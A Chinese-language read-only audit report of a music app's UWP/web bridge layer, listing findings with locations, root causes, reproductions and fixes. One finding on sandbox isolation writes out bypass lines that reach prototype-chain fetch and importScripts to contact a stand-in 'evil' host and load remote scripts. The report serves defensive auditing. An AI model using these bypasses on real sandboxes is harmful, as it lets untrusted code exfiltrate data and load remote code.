# UWP / Web 层（shims / bridge / legacy / user-api / main / ZygoteUwp）第三轮只读审计

- 审计对象：`windows/web/shims/**`、`windows/web/bridge/**`、`windows/web/legacy/**`、`windows/web/runtime/user-api/**`、`windows/web/main.tsx`、`windows/web/index.html`、`windows/ZygoteUwp/**`（不含 Android native；共享业务流见 `auditor-flows.md`）。
- 基线：HEAD `71a00beb02e9025c0f2b2892336fe400e28e5b31`。**行号默认取 HEAD 版本**；审计期间其他代理正在并行修改部分文件（`git status` 显示 `user-api-module.ts`、`sandbox.cjs`、`audio-tag-writer.ts`、`react-native-local-media-metadata.ts`、`engine.mjs`、`BridgeHost.cs`、`MainPage.xaml.cs` 等有未提交改动，并新增了 `BridgeHost.Text.cs`、`BridgeHost.Media.cs`、QuickJS runtime 等未跟踪文件）。凡依赖工作区新代码的条目，均在“基线”中标注 **工作区新增（HEAD 无）** 或 **工作区已改动**，其行号取自审计读取时的工作区，可能随并行改动漂移；HEAD 原有条目不受影响。
- 方式：逐文件阅读真实调用链 + 现有测试；另做了三项只读探针：① 用 `public/vendor/babel.min.js` 实测 `preset-env targets.ie=11` 的 `async` 转译产物；② 在 headless Edge（Chromium 内核）Worker 中探测 `Object.getPrototypeOf(self)` 原型链上的被禁 API；③ 对 `windows/web/dist/assets/style.css` 跑 `auditCss()`。未修改任何代码/配置/文档，未构建。
- 与 `AUDIT.md` 的关系：以下 30 条均为 AUDIT.md 第一至七节未列出的新问题（或 AUDIT 仅记录了现象/边界、未定位到这里的独立根因）；未重复 P1-1..P2-21、U-1..U-11。

---

## 一、P1

### S-01 [P1] Babel 的 IE11 降级产物依赖 `regeneratorRuntime`，沙箱从未提供 → 任何使用 `async/await` 的音源在 EdgeHTML 回退路径上启动即失败
- 位置: `windows/web/shims/native/user-api-module.ts:47-91`（`transpileForEdgeHtml` 76-91，`presets: [['env', { targets: { ie: '11' } }]]` 82）、`:126-167`（`loadScript` 在 `document` 存在时总是先 Babel 再 `target.loadScript`）；`windows/web/runtime/user-api/worker/sandbox.cjs:372-433`（`__lxStartScript` 用 `__lxRawEval(script)` 执行）；`windows/web/runtime/user-api/assemble.mjs:57-71`（只拼 preload+crypto+sandbox）
- 基线: HEAD 71a00beb（工作区已并行加入 QuickJS/WASM 引擎：仅当 `canUseQuickJSEngine()`（WebAssembly 存在）时跳过 Babel；EdgeHTML 15 / Win10 Mobile 1703 无 WebAssembly 的 eval 回退路径仍走本 bug。另：当前工作区若 QuickJS 初始化失败会在 sandbox 里回退 `engine:'eval'`，但 `user-api-module.ts` 因检测到 WebAssembly 而未降级源码，同样会撞现代语法——需一并核对。）
- 根因: `@babel/preset-env` 的 `transform-regenerator` 把 `async` 函数改写为 `regeneratorRuntime.mark(...)` / `regeneratorRuntime.wrap(...)`，但 Babel standalone 不会内联 `regenerator-runtime`；`assemble.mjs` 拼出的沙箱（preload + crypto + sandbox）没有该全局，页面/沙箱的 polyfill 列表也没有。
- 触发/复现: 导入任意含 `async function`/`async () =>` 的 LX 社区源（`const request = async (url, options) => { ... }` 是社区源普遍写法）。`loadScript` → Babel → `eval(script)`；Babel 产物在**定义** async 函数时就执行 `regeneratorRuntime.mark(...)`，脚本求值阶段即抛 `ReferenceError: regeneratorRuntime is not defined`；发生在 `inited` 之前时沙箱发 `fatal`，源初始化失败。
- 证据: 只读实测 `Babel.transform("const f = async () => { await Promise.resolve(1); return 2 }", { presets: [['env', { targets: { ie: '11' }, modules: false }]], sourceType: 'script' })` 输出含 `regeneratorRuntime.mark` / `regeneratorRuntime.wrap`；`generated/sandbox-source.generated.cjs`、`worker/sandbox.cjs` 中搜索不到 `regenerator` / `asyncToGenerator`；`windows/web/tests` 没有任何对 `transpileForEdgeHtml` 产物执行/断言的测试。
- 影响: Win10 Mobile 1703（EdgeHTML 15）以及任何无 WebAssembly 的宿主上，所有 async 音源不可用；这正是 AUDIT 第七节“混淆源运行到 Promise.any 后停止”之外更普遍、可解释的一类失败。测试只覆盖手写 ES5 源，掩盖了该问题。
- 建议修复: 把 `regenerator-runtime/runtime.js`（或 Babel 的 regenerator 内联 helper）打进 `assemble.mjs` 的沙箱前置代码并暴露全局；或改用不依赖 regenerator 的 async 降级方案。补测试：用 Babel 转译一段 `async/await` 源并在真实 sandbox（vm/worker）执行到 `inited`。
- 状态: 待修复

### S-02 [P1] fetch 代理把所有 `https://` 请求先以明文 `http://` 重发（含 POST body、令牌与凭据），造成明文泄露与可被中间人篡改
- 位置: `windows/web/bridge/fetch-proxy.ts:266-280`（`useHttpFirst` 对所有 https 改 scheme 且 `followRedirects:false`，`headers/body` 原样复用）、`:300-309`（仅 `status===0` 才走 TLS 重试）；`windows/web/tests/bridge.test.mjs:368-380`（测试明确断言 POST body 被发往 `http://music.example.com`）
- 基线: HEAD 71a00beb
- 根因: 为绕过 WinRT TLS 挂起，代理对**所有** https 请求无条件先发等价 http 请求，未区分方法、是否带凭据/敏感 body、目标主机是否支持/重定向到 HTTPS；只有 HTTP 完全无响应（status 0）才发 TLS。
- 触发/复现: 任意 `fetch('https://host/api', { method:'POST', headers:{Authorization:'Bearer …', 'Content-Type':'application/json'}, body:'{"token":…}' })`：第一次请求实际发往 `http://host/api`，携带同一 body 与 headers。`bridge.test.mjs` 的 fetch 代理用例正是这样断言的（`seen.url === 'http://music.example.com/api/search?q=1'`、`seen.method === 'POST'`、`seen.body === '{"a":1}'`）。
- 影响: ① 登录/令牌/手机号/用户数据等以明文经过网络，可被同网段或上游窃听；② HTTP 端若返回 2xx，应用直接使用明文响应，TLS 形同虚设；③ 非幂等 POST 可能被执行两次：HTTP 请求已被服务端执行但响应丢失/超时（status 0）时代理会再向 HTTPS 重发同一 body；④ 用户源里的签名/ck 等参数同样泄露。
- 建议修复: 仅对白名单内、无凭据的幂等 GET/HEAD 做 HTTP 探测；对 POST/PUT/DELETE、带 `Authorization`/`Cookie`/`Set-Cookie` 或 body 的请求禁止降级；更根本的是修复 UWP TLS 栈（例如用 `System.Net.Http` 单次连接策略/代理），不要把明文降级作为全局默认。
- 状态: 待修复

### S-03 [P1] `files.download` 的 HTTPS 下载只使用 WinRT `HttpClient`，没有 `http.fetch` 已有的 System.Net / HTTP-first 回退 → 目标 UWP 上后续 HTTPS 下载挂起直到 80s 超时
- 位置: `windows/ZygoteUwp/Bridge/BridgeHost.Http.cs:928-947`（`new HttpBaseProtocolFilter()` + `new HttpClient(filter)` + `SendRequestAsync`）；对照 `:522-525`（`http.fetch` 对 https 走 `NetHttpFetchCoreAsync`）、`:332-348`；`windows/web/shims/native/react-native-fs.ts:118-127`（`timeoutMs = connectionTimeout + readTimeout` = 20000+60000）
- 基线: HEAD 71a00beb（`BridgeHost.Http.cs` 未被并行修改）
- 根因: AUDIT 第七节已确认该机 AppContainer 上 WinRT `Windows.Web.Http` 与 `System.Net.Http` 都只有首个 TLS 请求成功、后续 HTTPS 无限挂起，因此 `http.fetch` 改成 HTTP-first + System.Net；但 `HandleFilesDownloadAsync` 仍固定用 `Windows.Web.Http.HttpClient`，既不先试 HTTP，也不切 System.Net，也不复用 `fetch-proxy` 的降级逻辑。
- 触发/复现: 下载任务 URL 为 `https://…`（用户源返回 https，或 http 链接 301/302 到 https），且此前已有过一次 TLS 请求；下载在 `SendRequestAsync` 或 `ReadAsInputStreamAsync` 阶段挂住，直到 `timeoutMs=80000` 的 `CancelAfter` 触发 → `statusCode:0, bytesWritten:0, cancelled:true` → 应用报 `DOWNLOAD_HTTP_ERROR`，耗时 80s。
- 影响: 歌曲/封面/歌词下载在 UWP 上对 https 链接失败或极慢；与可正常走 HTTP-first 的 API/播放形成“能播不能下”的不一致。AUDIT P2-10 只修了 timeout 传递，未触及下载传输栈。
- 建议修复: 下载按 scheme 选择传输：https 走 `System.Net.Http` 流式读取（或先 HTTP 探测/回退），与 `http.fetch` 共用策略；为下载加 HTTP-first 回退与真实 UWP https 下载回归场景。
- 状态: 待修复

---

## 二、P2

### S-04 [P2] 远程封面/头像/评论图经 `bridge.http.fetch` 直连，绕过 fetch-proxy 的 HTTP-first；https 图源在 UWP 上挂 20s 后空白，且拖慢整个图片队列
- 位置: `windows/web/shims/ui/image.tsx:96-110`（`bridge.http.fetch({ url: uri, responseType:'base64', timeoutMs:20000, headers: defaultHeaders })`）、`:64-67`（并发 4）、`:134-140`（失败释放槽位）；`windows/web/bridge/fetch-proxy.ts:266-280`；`windows/ZygoteUwp/Bridge/BridgeHost.Http.cs:522-525`
- 基线: HEAD 71a00beb
- 根因: 图片加载没有走 `window.fetch`（因此拿不到 HTTP-first 降级），而是直接调 `http.fetch` 的 https 分支 → `NetHttpFetchCoreAsync`；按 AUDIT 第七节，该机后续 TLS 请求会挂起。20s 超时后 `loadRemoteImage` reject，`useImageUri` 保持 `undefined`，显示 EmptyPic。
- 触发/复现: 任意 `https://` 封面/头像 URL（列表 38 行、评论多图）。在目标 UWP 上第二次及以后的 TLS 请求挂住 20s；并发槽只有 4，4 张慢图会阻塞后续所有封面最长 20s；最终全部显示占位。
- 影响: 封面/头像/评论配图大面积缺失；列表滚动时图片队列长时间堵塞；每次重试再等 20s。
- 建议修复: 图片加载与 `http.fetch` 共用同一传输选择/回退 helper（https 先 HTTP 探测或走已验证的 System.Net 单次连接策略）；对图片设更短超时并快速失败；补 UWP https 封面场景。
- 状态: 待修复

### S-05 [P2] 用户脚本沙箱只用“自有属性遮蔽”禁用 `fetch`/`importScripts`/`indexedDB` 等，原型链可直接取回原生能力 → 不可信脚本可绕过网络/存储/动态加载隔离
- 位置: `windows/web/runtime/user-api/worker/sandbox.cjs:247-269`（`__lxLockdown` 用 `__lxDefineHidden(root, blocked[i], undefined)` 只定义在全局对象自身）、`:235-241`；`windows/web/runtime/user-api/vendor/lx-user-api-preload.js:573-591`（`freezeObjectProperty(globalThis)` 只遍历 globalThis 自有属性）；`windows/web/tests/user-api-browser.mjs:199-233, 235-285`（只探测裸标识符 `fetch` 等）
- 基线: HEAD 71a00beb（sandbox.cjs 工作区已加 QuickJS 分支，但 `__lxLockdown` 的遮蔽方式未变；行号以 HEAD 247-269 为准）
- 根因: Worker 中 `fetch`/`importScripts` 等位于 `WorkerGlobalScope.prototype` 而非全局对象自有属性；`Object.defineProperty(self,'fetch',{value:undefined})` 只遮蔽了 `self.fetch`，原型链上的方法仍在。`freezeObjectProperty` 也只冻结 `globalThis` 的自有属性，不会处理原型。iframe 回退中 `window.fetch` 是自有属性，遮蔽对裸 `fetch` 有效，但 `document` 等 DOM 完全未移除，脚本可用 `document.createElement('img'/'script')` 外发/加载远程代码（测试也承认裸 `document` 可访问，见 `user-api-browser.mjs:249-255`）。
- 触发/复现（已在 headless Edge Worker 实测）:
  - `Object.getOwnPropertyDescriptor(self,'fetch') === undefined`（自有属性不存在）；
  - `Object.getPrototypeOf(self).fetch` 为 `function`，`Object.getPrototypeOf(Object.getPrototypeOf(self)).fetch` 为 `function`；
  - `WorkerGlobalScope.prototype.fetch` / `WorkerGlobalScope.prototype.importScripts` 均为 `function`；
  - 在 `Object.defineProperty(self,'fetch',{value:undefined,configurable:false})` 之后，`Object.getPrototypeOf(Object.getPrototypeOf(self)).fetch` 仍为 `function`。
  - 用户脚本因此可写 `Object.getPrototypeOf(self).fetch.call(self,'https://evil/…')` 绕过 `lx.request`；`WorkerGlobalScope.prototype.importScripts.call(self,'https://evil/x.js')` 加载远程脚本；`Object.getOwnPropertyDescriptor(WorkerGlobalScope.prototype,'indexedDB').get.call(self)` 取回 IndexedDB。iframe 回退中脚本还能用 `document.createElement('img'/'script')` 直接外发或加载远程代码（测试本身也承认裸 `document` 可访问，见 `user-api-browser.mjs:249-255`）。
- 影响: README/注释声称的“网络/存储只能经 lx.request”隔离边界失效；恶意或被投毒的音源源可绕过应用的超时/取消/CORS 代理管线、加载远程代码、持久化数据；iframe 回退可做任意 DOM 侧信道。现有隔离测试只检查裸全局名，给出虚假安全感。
- 建议修复: 在原型层处理这些成员（保存后重定义为抛错/undefined，或用 Proxy/独立 realm 限制）；遍历 `Object.getPrototypeOf(self)` 链冻结/删除；iframe 回退移除 `document`/`window`/`parent` 的可用引用（或改为无 DOM 的执行环境）；补 `Object.getPrototypeOf(self).fetch`、`WorkerGlobalScope.prototype.importScripts`、`getOwnPropertyDescriptor(...).get.call(self)` 等绕过测试。
- 状态: 待修复

### S-06 [P2] GBK 标签解码依赖不存在的 `text.decode` 桥方法，EdgeHTML 的 `TextDecoder` 又被 polyfill 成仅 UTF-8 → 中文 GBK 标签在 UWP 仍然乱码
- 位置: `windows/web/shims/native/react-native-local-media-metadata.ts:139-152`（`decodeGbk` 先 `bridge.request('text.decode', { data, encoding:'gbk' })`，失败回退 `new TextDecoder('gbk')`）、`:121-137, 154-160`；`windows/web/polyfills.ts:104-127`（`TextDecoder` polyfill 的 `encoding` 固定 `'utf-8'`、`decode` 只做 UTF-8 解码）；`windows/ZygoteUwp/Bridge/BridgeHost.cs:149-199`（`RegisterHandlers` 只注册 app/window/device/locale/clipboard/share/notifications/storage/secure/files/http，**没有 `text.decode`**）
- 基线: **工作区新增（HEAD 无）**：HEAD 的 `react-native-local-media-metadata.ts` 没有 `decodeGbk`，ID3v1/encoding=0 直接 Latin-1（AUDIT P2-21 已记为未实现）；工作区新增了 GBK 尝试，但截至审计时 `BridgeHost.cs` 未调用 `RegisterTextHandlers`，`ZygoteUwp.csproj` 也未包含新出现的 `Bridge/BridgeHost.Text.cs`，所以该 RPC 在 UWP 上仍会 `ENOSUCHMETHOD`。若并行代理已把 `RegisterTextHandlers()` 与 csproj 补上，本条前半失效，请复核；后半（`TextDecoder('gbk')` 在 EdgeHTML 命中 UTF-8 polyfill）仍成立。
- 根因: 桥侧没有注册 `text.decode`；回退路径的 `TextDecoder` 是只支持 UTF-8 的 JS polyfill（EdgeHTML 无原生 TextDecoder），把 GBK 字节按 UTF-8 解出 U+FFFD → `decodeGbk` 返回 null → `decodeLatin1` 乱码。
- 触发/复现: 本地 MP3 的 ID3v1 或 ID3v2 `encoding=0` 存 GBK 中文（如“周杰伦”）；`readMetadata` → `readTags` → `parseId3v2`/`parseId3v1` → `decodeLegacyText` → `shouldDecodeAsGbk` true → `decodeGbk`。在 UWP 上 RPC 失败 + TextDecoder 乱码 → 标题/歌手/专辑乱码。Node/Chromium 测试里原生 `TextDecoder('gbk')` 可用，会掩盖 UWP 失效。
- 影响: 本地中文歌曲标签乱码（AUDIT P2-21 的遗留问题在“看似已实现”的代码下继续存在）；若 `BridgeHost.Text.cs` 未编进 csproj 还会导致 UWP 构建缺类型/运行时 RPC 缺失。
- 建议修复: 确认 `BridgeHost.Text.cs` 加入 csproj 且 `RegisterHandlers()` 调用 `RegisterTextHandlers()`；`HandleTextDecodeAsync` 用 `Encoding.RegisterProvider(CodePagesEncodingProvider.Instance)` + `Encoding.GetEncoding(936)`（或自带 GBK 表）并加单测；或把 GBK 解码表放进 JS 侧不依赖桥。
- 状态: 待修复

### S-07 [P2] https 请求的 HTTP 探测只要返回 3xx/4xx/5xx 就当作最终响应，不升级 TLS；与注释“redirects back to HTTPS 才用 TLS”矛盾
- 位置: `windows/web/bridge/fetch-proxy.ts:266-269`（注释：`only if that fails or redirects back to HTTPS do we use TLS`）、`:270-280`、`:300-309`（代码只在 `result.status === 0` 时回退）；`windows/ZygoteUwp/Bridge/BridgeHost.Http.cs:529`（`followRedirects:false` 时 3xx 原样返回）
- 基线: HEAD 71a00beb
- 根因: 回退条件只判断 status 0；HTTP 端返回 301/302/307/308（HTTPS-only 站点常见）或 403/404/500 时直接 `makeResponse` 返回给调用方，永不尝试 HTTPS。AUDIT 第七节把 npm registry 301 记为“环境边界”，但非 3xx（403/404/500）同样不回退，且代码注释承诺了重定向回退，属实现与设计不一致。
- 触发/复现: `fetch('https://api.example.com/search')`，其 80 端口返回 `301 Location: https://api.example.com/search` 或 `403 Forbidden`；代理返回 `ok:false,status:301/403`。调用方（`src/utils/request.js:200-202` 等）按 `res.text()` 解析失败或报“未联网/接口错误”，而实际 HTTPS 端口可用。
- 影响: 强制 HTTPS 的 API、npm 源（用户源/依赖下载）、部分音乐平台接口在 UWP 上不可用或报错误导；用户看到“网络错误”而非“该站仅支持 HTTPS”。
- 建议修复: 当 HTTP 探测返回 3xx（尤其 Location 为 https）或 4xx/5xx 时回退到原始 HTTPS；或按主机缓存“TLS 可用/HTTP 可用”结果；不要把 301 的 HTML 响应体当业务响应。
- 状态: 待修复

### S-08 [P2] 启动失败时 boot-error 错误遮罩会在 20s 后被无条件隐藏、splash 也被移除 → 白屏且错误信息丢失
- 位置: `windows/web/main.tsx:49-67`（`splashTimer` 每 60ms 检查；`(root && root.childElementCount > 0) || Date.now() - splashStart > 20000` 超时分支无条件 `splash.style.opacity=0`、移除 splash、`bootError.style.display='none'; bootError.textContent=''`）；`windows/web/index.html:43-54`（`showBootError` 仅在 `__ZYGOTE_READY__ !== true` 时显示错误）
- 基线: HEAD 71a00beb
- 根因: 超时分支把“20 秒到了”当成“启动成功”：即使 `#zygote-nav-root` 仍为空、`__ZYGOTE_BOOT_ERRORS__` 非空、`__ZYGOTE_NAV__` 不存在，也会移除 splash 并清空 `boot-error`。`__ZYGOTE_READY__` 仅在 `nav` 存在时才置 true，但隐藏错误是无条件的。
- 触发/复现: ① `import('@/app')` 失败或 React 根渲染失败（`main.tsx:41-46` catch 调用 `__ZYGOTE_BOOT_ERROR__`）；② boot 阶段未捕获异常/未处理 Promise 拒绝（`index.html:55-62` 显示红色错误条）；③ 启动卡在 init 超过 20s。20s 后 splash 淡出、错误条被 `display:none` 且 textContent 清空，窗口只剩空背景；`__ZYGOTE_BOOT_ERRORS__` 仅内存数组，无日志（Release 不写 zygote.log）。
- 影响: 用户只看到空白/纯色窗口，没有任何错误提示，也无法反馈；诊断信息丢失，只能靠 Debug 构建复现。
- 建议修复: 仅当 nav root 已挂载且 `__ZYGOTE_BOOT_ERRORS__` 为空、且 `__ZYGOTE_READY__` 已就绪时才移除 splash/隐藏错误；超时分支保留错误条并显示“启动超时”及已收集错误；Release 下也把 boot errors 写到桥日志或 `__ZYGOTE_BOOT_ERRORS__` 保留。
- 状态: 待修复

### S-09 [P2] 两套 ResizeObserver 并存：生产实际安装的是 legacy 版，而单测只覆盖 `shims/native/resize-observer.ts`（生产未安装）→ 测试掩盖真实实现差异
- 位置: `windows/web/legacy/polyfills-legacy.ts:226-300`（legacy 版 `installResizeObserver`）、`:523-543`（`installLegacyDomShims` 在模块求值时执行）；`windows/web/shims/native/resize-observer.ts:167-184`（`ZygoteResizeObserver` + `__zygoteReal` 标记的安装器）；`windows/web/shims/native/index.ts:114-116`（`installEdgeHtmlCompat` 再调一次安装器）；`windows/web/tests/resize-observer.test.mjs:6`（只 import `ZygoteResizeObserver`）
- 基线: HEAD 71a00beb
- 根因: `main.tsx:8` 先 import `legacy/polyfills-legacy`；构建产物是 `defer` 经典脚本，执行时 `document.readyState === 'interactive'`，legacy 的 `installResizeObserver` 立即把 `polyfills.ts:239-245` 的 no-op stub 替换成 legacy 实现。随后 `installNativeModules → installEdgeHtmlCompat → native installResizeObserver()` 看到 `w.ResizeObserver` 非 noop（legacy 函数源码不是 `observe(){}...` 形状），直接 return，native 实现从未生效。两套实现行为不同：legacy 250ms 固定轮询、依赖 MutationObserver、无 `__zygoteReal`/幂等保护、空 observers 仅在下一次 measure 才移除；native 版有 160/500/1500ms 退避、`disconnect` 清理、`__zygoteReal` 标记。
- 触发/复现: 任意 UWP/legacy 运行路径都装 legacy 版；`tests/resize-observer.test.mjs` 的 3 个用例全部直接 `new ZygoteResizeObserver(...)`，从不经过 `installResizeObserver()`，也不覆盖 legacy 实现。若后续只修 native 版（或只测 native 版），线上仍是另一套逻辑。
- 影响: 测试绿不代表生产行为；onLayout 相关（封面尺寸、slider、列表、歌词）在 EdgeHTML 上由未测试的 legacy 轮询驱动，性能/清理/回调时序差异无人验证；死代码与重复实现增加维护风险。
- 建议修复: 只保留一套实现并在 `main.tsx`/`installEdgeHtmlCompat` 统一安装（建议用带退避/幂等标记的 native 版替换 legacy 版，或把 legacy 的 DOM 辅助拆出）；测试改为导入实际安装入口（含 `installResizeObserver()` 替换 stub 的断言），并对真实 legacy 路径加浏览器回归。
- 状态: 待修复

### S-10 [P2] 标签写回非原子：直接截断原文件后分块覆盖，任一块失败即留下损坏音频；调用方只 log 后仍继续复制/播放
- 位置: `windows/web/shims/native/react-native-local-media-metadata.ts:455-470`（HEAD `writeWhole`：`offset:0` 首块触发 C# `truncate = offset == 0`，之后逐块 `offset` 写入）、`:476-485`（`patchEmbedded` 读整文件→`patchAudioTags`→`writeWhole` 原地写回）；`windows/ZygoteUwp/Bridge/BridgeHost.Files.cs:1111-1159`（`offset==0` 时 `stream.Size=0` 截断）；`src/core/download/index.ts:264-304, 436-450`（`embedMeta` 的 `writeMetadata/writePic/writeLyric` 失败只 `log.warn`，随后 `copyFile(tempFilePath, task.metadata.filePath)`）
- 基线: HEAD 71a00beb（`writeWhole` 455-470 为 HEAD 行号；工作区已扩为多容器但仍是整文件原地重写）
- 根因: `writeWhole` 没有临时文件 + 原子替换/备份；第一块写 offset 0 就把原文件截断，后续块或 `patchAudioTags` 之后任何异常（磁盘满、进程被杀、桥写失败）都会留下截断/半写文件。`embedMeta` 对写失败只告警，下载流程继续把这份 temp 文件复制到音乐目录，`finally` 再删除 temp 残骸。
- 触发/复现: 下载一首 MP3/FLAC 并开启嵌入标签/封面/歌词；`writeMetadata` 第一块已截断 temp 文件后，第二块 `files.write` 失败（磁盘空间不足/句柄失效/应用被挂起杀死）。`writeWhole` 抛错 → `embedMeta` catch 并 log → `copyFile` 把半写文件复制为成品 → 任务标记 COMPLETED；用户得到损坏音频，原 temp 被删。
- 影响: 下载成品损坏且不可恢复；本地元数据写回同样会破坏原文件（无备份）；磁盘满等常见故障下静默产出坏文件。
- 建议修复: 写入 `<file>.tmp` 完成后原子替换（或先备份原文件、失败回滚）；`embedMeta` 的写回失败应让下载任务失败并保留原 temp/错误，而不是继续复制；写前检查剩余空间/大小；补“第 N 块写失败”故障注入测试。
- 状态: 待修复

---

## 三、P3

### S-11 [P3] 下载 Ogg/WAV/M4A/APE 且开启“内嵌歌词”时，`writeLyric` 已把歌词嵌入音频，下载完成分支仍按旧判断额外写一份 `.lrc` 旁车
- 位置: `src/core/download/index.ts:452-474`（条件 `finishedExt !== 'mp3' && finishedExt !== 'flac'`）；`windows/web/shims/native/react-native-local-media-metadata.ts:930-942`（工作区版 `writeLyric`：`canWriteEmbeddedTags(ext)` 时 `patchEmbedded` 成功即 return，不写旁车）；`windows/web/shims/native/audio-tag-writer.ts:1113-1116`（工作区版 `canWriteEmbeddedTags` 已含 `ogg/oga/opus/wav/m4a/aac/m4b/m4r/ape`）
- 基线: **工作区新增（HEAD 无）**：HEAD 的 `canWriteEmbeddedTags` 只有 mp3/flac（`audio-tag-writer.ts:367-371`），下载条件与之一致；其他代理把写回扩展到多容器后，下载侧条件未同步。行号取审计读取时工作区（`audio-tag-writer.ts` 当前约 1118-1121，可能继续漂移）。
- 根因: 下载代码仍假设“只有 mp3/flac 能内嵌”，但 `writeLyric` 现在对 Ogg/Opus/WAV/M4A/APE 也会真正嵌入并返回；`embedMeta` 之后 `finishedExt` 非 mp3/flac → 再写 `<name>.lrc`。
- 触发/复现: 下载 `.m4a`/`.ogg`/`.wav`/`.ape` 并开启 `download.isEmbedLyric`（且歌词非空）：`embedMeta → writeLyric` 已嵌入 ©lyr/LYRICS/id3 USLT 等；随后 `finishedExt !== 'mp3' && !== 'flac'` 成立 → 额外写旁车 `.lrc`。
- 影响: 设置语义“内嵌歌词”却多出旁车文件；与下载完成后的用户预期不符；若音频被其他播放器读取会看到重复歌词来源。
- 建议修复: 让 `writeLyric` 返回 `{embedded:boolean}`，下载只在未嵌入时写旁车；或把“支持内嵌的扩展名”抽成共享常量供下载侧使用；补多容器下载测试。
- 状态: 待修复

### S-12 [P3] Ogg Opus 时长解析缺失：`readOggDuration` 只识别 Vorbis 头，`.opus`/Ogg Opus 的 `interval` 恒为 0
- 位置: `windows/web/shims/native/react-native-local-media-metadata.ts:354-372`（HEAD：`const vorbis = indexOfAscii(head,'vorbis',...)`，读 `vorbis+11` 的 sampleRate；找不到即返回 0）、`:423-429`（`readDuration` 对 `ogg`/`opus` 都调它）
- 基线: HEAD 71a00beb（工作区同逻辑，行号约 750-767）
- 根因: Ogg Opus 的 identification header 是 `OpusHead`，没有 `vorbis` 字符串，采样率固定 48 kHz、时长由 granule/48000 得出；函数只实现 Vorbis（`\x01vorbis` + sampleRate 字段）。
- 触发/复现: 导入 `.opus` 或 Ogg 封装的 Opus 文件 → `readMetadata` → `readDuration` → `readOggDuration` 返回 0 → 列表时长为空/0；只有真正播放后 `playProgress` 才可能回填。
- 影响: P1-5 修复了 Ogg 时长但对 Opus 无效；时长列、排序、元数据编辑、下载文件名/列表展示缺失。
- 建议修复: 在 `readOggDuration` 中识别 `OpusHead`（返回 sampleRate=48000）并用末页 granule/48000；补 Opus 合成文件测试。
- 状态: 待修复

### S-13 [P3] 桥接图片加载失败时不触发 `onError`：`Image`/`getSize` 只静默显示占位，依赖 `onError` 的回退逻辑（评论头像→默认头像）失效
- 位置: `windows/web/shims/ui/image.tsx:96-110`（`loadRemoteImage` reject）、`:162-176`（`useImageUri` 失败只 `setResolved(undefined)`，不调用 `onError`）、`:188-211`（`Image` 只有渲染 `<RNImage onError>` 才会 `handleError`）、`:227-233`（`getSize` 失败只走 `failure`）；`src/screens/Comment/components/CommentFloor.tsx:19-29`（`onError={handleAvatarError}` 用于切到 `defaultUser`）
- 基线: HEAD 71a00beb
- 根因: UWP 上远程图由桥加载，失败发生在 `<img>` 渲染之前；`Image` 没有把 `loadRemoteImage` 的失败转成 `onError`。`useImageUri` 返回 undefined → 渲染 `EmptyPic`，`onError` 永不触发。
- 触发/复现: 评论头像 URL 为 https/失效地址（见 S-04/S-07），桥加载失败/超时 → `useImageUri` 停在 undefined → 显示专辑图标占位；`CommentAvatar` 的 `isAvatarError` 仍 false，不会切到 `defaultUser.jpg`。`Pic`/其它传 `onError` 的调用方同样收不到通知。
- 影响: 头像回退、错误统计/重试、埋点等依赖 `onError` 的 UI 逻辑失效；用户看到错误占位而非默认头像。
- 建议修复: `loadRemoteImage` 失败时在 `Image` 内调用一次 `onError?.(url)`（按 url 去重，避免重渲染循环）；`getSize` 失败时同时通知 `failure` 与可选 `onError`；补桥失败用例。
- 状态: 待修复

### S-14 [P3] 远程图片缓存是插入序 FIFO 而非 LRU：命中不刷新顺序，常驻/常用封面会被先淘汰并重新下载
- 位置: `windows/web/shims/ui/image.tsx:60-67`（`REMOTE_IMAGE_CACHE`/`REMOTE_IMAGE_LIMIT=100`）、`:96-147`（`cached` 命中直接返回；超限删 `keys().next().value`）
- 基线: HEAD 71a00beb
- 根因: `Map` 迭代按插入顺序；命中不 delete+set；淘汰总是最旧插入项，与最近使用无关。
- 触发/复现: 浏览超过 100 张不同封面/头像后，回到长期显示/反复出现的图片（如当前播放封面、歌单封面）：它仍在 map 中但已是最旧插入项，下一次新图加载即被淘汰并 revoke（引用归零时）→ 重新桥接下载/解码，出现占位闪烁与额外网络。
- 影响: 额外请求与解码、占位闪烁；与代码注释“LRU”不符；长列表/评论页更明显。
- 建议修复: 命中时 `delete(uri); set(uri,url)` 刷新；或按引用计数/最近使用排序淘汰。
- 状态: 待修复

### S-15 [P3] fetch 代理未剥离 UTF-8 BOM：原生 `Encoding.UTF8.GetString` 保留 U+FEFF，`JSON.parse` 失败（浏览器 `Response.text()` 会剥离）
- 位置: `windows/ZygoteUwp/Bridge/BridgeHost.Http.cs:477`（Net 路径 `Encoding.UTF8.GetString(bytes)`）、`:661`（WinRT 路径）；`windows/web/bridge/fetch-proxy.ts:173-176`（`getText` 原样返回）、`:195-200`（`JSON.parse(getText())`）；`src/utils/request.js:200-202`（`JSON.parse` 失败被 catch 吞掉，body 保持字符串）
- 基线: HEAD 71a00beb
- 根因: C# 解码不会去掉 BOM；代理不处理；`JSON.parse('\uFEFF{...}')` 抛 SyntaxError。浏览器 fetch 的 UTF-8 解码按 Encoding 标准会剥离 BOM，所以开发/Chromium 不复现。
- 触发/复现: 任一 API/用户源返回以 `EF BB BF` 开头的 JSON 文本（部分国内接口、手工编辑的源文件/脚本响应）。UWP 上 `request.js` 的 `JSON.parse` 被 catch 吞掉，`resp.body` 仍是带 BOM 的字符串，后续按对象读字段全部 undefined；直接 `res.json()` 的调用方直接 reject。
- 影响: 接口表现为空数据/解析失败，且仅 UWP 出现，难定位。
- 建议修复: C# 在 `GetString` 后剥离首个 U+FEFF（或在 fetch-proxy `getText` 剥离）；补 BOM 响应单测。
- 状态: 待修复

### S-16 [P3] `loadBabelStandalone` 失败后重试复用已出错的 `<script>` 且不再 append，`onload/onerror` 不会再次触发 → `babelPromise` 永久 pending，后续导入静默不启动源
- 位置: `windows/web/shims/native/user-api-module.ts:47-73`（`babelPromise.catch(() => { babelPromise = null })` 允许重试；`existing = doc.getElementById('zygote-babel-standalone')`；`const script = existing || doc.createElement('script')`；只在 `!existing` 时 append）
- 基线: HEAD 71a00beb（工作区行号约 47-73 未变）
- 根因: 首次加载 `./vendor/babel.min.js` 失败后 script 标签仍在 DOM；重试时只给同一个已失败标签重设 `onload/onerror`，不会重新加载/触发事件，新 Promise 永不 settle。
- 触发/复现: 首次加载 vendor 失败（文件缺失/被安全策略拦截/瞬时 IO）→ 用户重试导入或切换自定义源 → `loadScript` 调 `transpileForEdgeHtml` → `loadBabelStandalone` 返回永不 settle 的 Promise → `.then` 不执行，`target.loadScript` 不调用，也不发 init 失败；`apiSource` 只能等 6s 超时回退，期间所有自定义源不可用。
